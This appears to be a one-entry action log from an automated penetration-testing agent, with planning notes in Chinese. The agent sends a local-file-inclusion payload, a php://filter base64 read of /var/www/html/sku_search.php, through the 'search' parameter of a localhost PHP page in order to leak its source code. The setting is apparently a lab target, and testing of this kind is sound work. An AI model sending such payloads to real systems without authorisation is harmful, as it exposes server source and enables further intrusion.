# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含base64编码的PHP源码","directly_call_identifier":"lfi_search_param_php_filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"search=php://filter/convert.base64-encode/resource=/var/www/html/sku_search.php","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_search.php"},"next_movements":[{"content":"尝试通过search参数触发LFI读取源码","id":"vuln_exploit","op":"doing"}]}
```

